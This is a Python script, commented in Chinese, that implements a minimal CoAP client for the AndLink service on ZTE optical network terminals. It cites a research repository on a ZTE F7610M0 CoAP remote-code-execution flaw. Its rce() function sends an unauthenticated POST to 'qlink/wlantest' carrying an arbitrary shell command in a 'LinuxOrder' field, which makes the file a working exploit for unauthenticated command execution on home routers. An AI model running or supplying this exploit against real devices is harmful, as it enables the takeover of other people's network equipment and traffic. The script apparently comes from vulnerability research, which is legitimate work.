#!/usr/bin/env python3
"""最小 CoAP 客户端 (UDP 5683, AndLink 服务)。

方法参考 Viper-Boss/zte-f7610m0-coap-rce-research。
已知问题: 设备侧随机丢包 + 512 字节响应截断, 长输出请先写文件再分块读。
"""
import os, socket, random, sys

HOST = os.environ.get("ONT_HOST", "192.168.1.1")
PORT = int(os.environ.get("ONT_COAP_PORT", "5683"))


def encode_opt(delta, val):
    out = b""
    length = len(val)
    if delta < 13:
        out += bytes([(delta << 4) | (length if length < 13 else 13)])
    elif delta < 269:
        out += bytes([(13 << 4) | (length if length < 13 else 13), delta - 13])
    else:
        out += bytes([(14 << 4) | (length if length < 13 else 13)]) + (delta - 269).to_bytes(2, "big")
    if length >= 13:
        out += bytes([length - 13])
    return out + val


def build(code, path, payload=b"", token=None, mid=None):
    token = token or bytes([random.randint(1, 255)])
    mid = mid or random.randint(1000, 60000)
    out = bytes([0x41, code, mid >> 8, mid & 0xFF]) + token
    prev = 0
    for seg in path.strip("/").split("/"):
        if not seg:
            continue
        out += encode_opt(11 - prev, seg.encode())
        prev = 11
    if payload:
        out += b"\xff" + payload
    return out


def parse(data):
    ver_tkl = data[0]
    code = data[1]
    mid = int.from_bytes(data[2:4], "big")
    tkl = ver_tkl & 0x0F
    i = 4 + tkl
    opts = {}
    delta = 0
    payload = b""
    try:
        while i < len(data):
            b1 = data[i]
            if b1 == 0xFF:
                payload = data[i + 1:]
                break
            d = b1 >> 4
            l = b1 & 0x0F
            if d == 13:
                d = data[i + 1] + 13; i += 1
            elif d == 14:
                d = int.from_bytes(data[i+1:i+3], "big") + 269; i += 2
            delta += d
            if l == 13:
                l = data[i + 1] + 13; i += 1
            elif l == 14:
                l = int.from_bytes(data[i+1:i+3], "big") + 269; i += 2
            val = data[i + 1:i + 1 + l]
            i += 1 + l
            opts.setdefault(delta, []).append(val.decode("utf-8", "replace"))
    except Exception:
        pass
    return {"code": code, "mid": mid, "opts": opts, "payload": payload}


def fmt_code(c):
    return f"{(c >> 5) & 7}.{c & 31}"


def request(method, path, payload=b"", timeout=5, retries=3):
    """带重试: 设备会随机丢包, 建议至少 3 次。"""
    code = 0x01 if method == "get" else 0x02
    for _ in range(retries):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        try:
            s.sendto(build(code, path, payload), (HOST, PORT))
            data, _ = s.recvfrom(65535)
            return parse(data)
        except socket.timeout:
            continue
        finally:
            s.close()
    return None


def rce(cmd: str, timeout=5, retries=4):
    """POST /qlink/wlantest {"LinuxOrder": "<shell>"} -> 任意命令执行 (未认证)。"""
    import json
    payload = json.dumps({"LinuxOrder": cmd}).encode()
    r = request("post", "qlink/wlantest", payload, timeout=timeout, retries=retries)
    return r


if __name__ == "__main__":
    m, p = sys.argv[1], sys.argv[2]
    body = sys.argv[3].encode() if len(sys.argv) > 3 else b""
    r = request(m, p, body)
    if r is None:
        print("No response (可能被限流/丢包, 重试)")
    else:
        print(f"[{fmt_code(r['code'])}] mid={r['mid']}")
        print(r["payload"].decode("utf-8", "replace"))
